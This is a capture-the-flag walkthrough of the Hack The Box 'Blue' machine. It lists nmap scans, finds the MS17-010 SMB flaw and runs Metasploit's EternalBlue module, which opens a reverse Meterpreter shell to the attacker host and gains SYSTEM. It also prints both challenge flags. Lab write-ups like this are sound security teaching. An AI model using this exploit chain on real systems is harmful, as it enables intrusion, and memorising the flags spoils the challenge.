>[!tldr] Blue, while possibly the most #easy on Hack The Box, demonstrates the severity of the EternalBlue exploit, which has been used in multiple large-scale ransomware and crypto-mining attacks since it was leaked publicly.

# Guided Mode

## Task 1. `How many open TCP ports are listening on Blue? Don't include any 5-digit ports.`
1. We will use `nmap`
```shell
❯ nmap -sT -p- -Pn 10.129.110.70
<SNIP>
PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
#
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49155/tcp open  unknown
49156/tcp open  unknown
49157/tcp open  unknown
```
- **Task 1:** `3`


## Task 2. `What is the hostname of Blue?`
1. I used nmap again with `-sCV` to get more info about the machine
```shell
❯ nmap -sCV -p135,139,445 -Pn 10.129.110.70
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-03 13:57 -0500
Nmap scan report for 10.129.110.70
Host is up (0.043s latency).

PORT    STATE SERVICE      VERSION
135/tcp open  msrpc        Microsoft Windows RPC
139/tcp open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds Windows 7 Professional 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
Service Info: Host: HARIS-PC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery:
|   OS: Windows 7 Professional 7601 Service Pack 1 (Windows 7 Professional 6.1)
|   OS CPE: cpe:/o:microsoft:windows_7::sp1:professional
|   Computer name: haris-PC
|   NetBIOS computer name: HARIS-PC\x00
```
- **Task 2:** `haris-PC`

## Task 3. `What operating system is running on the target machine? Give a two-word answer with a name and high-level version.`
1. From the output from before we know its a `Windows 7` machine
```shell
Host script results:
| smb-os-discovery:
|   OS: Windows 7 Professional 7601 Service Pack 1 (Windows 7 Professional 6.1)
```
- **Task 3:** `Windows 7`

## Task 4. `How many SMB shares are available on Blue?`
1. I used nmap script `smb-enum-shares` while targeting smb ports
```shell
❯ nmap -p139,445 -Pn 10.129.110.70 --script "smb-enum-share*"
<SNIP>

Host script results:
| smb-enum-shares:
|   account_used: guest
|   \\10.129.110.70\ADMIN$:
|     Type: STYPE_DISKTREE_HIDDEN
|     Comment: Remote Admin
|     Anonymous access: <none>
|     Current user access: <none>
|   \\10.129.110.70\C$:
|     Type: STYPE_DISKTREE_HIDDEN
|     Comment: Default share
|     Anonymous access: <none>
|     Current user access: <none>
|   \\10.129.110.70\IPC$:
|     Type: STYPE_IPC_HIDDEN
|     Comment: Remote IPC
|     Anonymous access: READ
|     Current user access: READ/WRITE
|   \\10.129.110.70\Share:
|     Type: STYPE_DISKTREE
|     Comment:
|     Anonymous access: <none>
|     Current user access: READ
|   \\10.129.110.70\Users:
|     Type: STYPE_DISKTREE
|     Comment:
|     Anonymous access: <none>
|_    Current user access: READ
```
- **Task 4:** `5`

## Task 5. `What 2017 Microsoft Security Bulletin number describes a remote code execution vulnerability in SMB?`
1. I used nmap script `smb-vuln*` to find vulnerabilities
```shell
❯ nmap -p139,445 -Pn 10.129.110.70 --script "smb-vuln*"
<SNIP>
Host script results:
|_smb-vuln-ms10-054: false
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|       A critical remote code execution vulnerability exists in Microsoft SMBv1
|        servers (ms17-010).
|
|     Disclosure date: 2017-03-14
|     References:
|       https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
```
- The first vulnerable exploit name is the answer
- **Task 5:** `MS17-010`

## Task 6. `Optional question: A worm was set loose on the internet in May 2017 propagating primarily through MS17-010. What is the famous name for that malware?
`
1. If you were to look closely at the article's linked, you will see the name of the worm
```shell
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|       A critical remote code execution vulnerability exists in Microsoft SMBv1
|        servers (ms17-010).
|
|     Disclosure date: 2017-03-14
|     References:
|       https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
```
- https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/
- **Task 6:** `wannacry`

## Task 7. `What user do you get execution with when exploiting MS17-010? Include the full name, including anything before a .`
1. I used `msfconsole`
```shell
msf > search CVE-2017-0143

Matching Modules
================

   #   Full Name                                      Disclosure Date  Rank     Check  Name
   -   ---------                                      ---------------  ----     -----  ----
   0   exploit/windows/smb/ms17_010_eternalblue       2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
   1     \_ target: Automatic Target
```
- *I used `Automatic Target`*

2. Let's set options and execute! 
	1. **SUCCESS**
```shell
msf exploit(windows/smb/ms17_010_eternalblue) > run
[*] Started reverse TCP handler on 10.10.14.108:4444
[*] 10.129.110.70:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 10.129.110.70:445     - Host is likely VULNERABLE to MS17-010! - Windows 7 Professional 7601 Service Pack 1 x64 (64-bit)
<SNIP>
[+] 10.129.110.70:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 10.129.110.70:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 10.129.110.70:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[*] Meterpreter session 1 opened (10.10.14.108:4444 -> 10.129.110.70:49160) at 2026-12-03 14:18:01 -0500

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```
- **Task 7:** `NT AUTHORITY\SYSTEM`

## User Flag
1. I did some enumeration and found the `user.txt` inside `haris` user
```shell
C:\Windows\system32>type C:\Users\haris\Desktop\user.txt
type C:\Users\haris\Desktop\user.txt
7555991f6363bcfc0575d61e82c61d7d
```
- **User Flag:** `7555991f6363bcfc0575d61e82c61d7d`

## Root Flag
1. Also within Users was `Administrator` which I assumed correctly to have the flag
```shell
C:\Windows\system32>type C:\Users\Administrator\Desktop\root.txt
type C:\Users\Administrator\Desktop\root.txt
77ccbadedc87f7ffaa581fde5622c212
```
- **Root Flag:** `77ccbadedc87f7ffaa581fde5622c212`

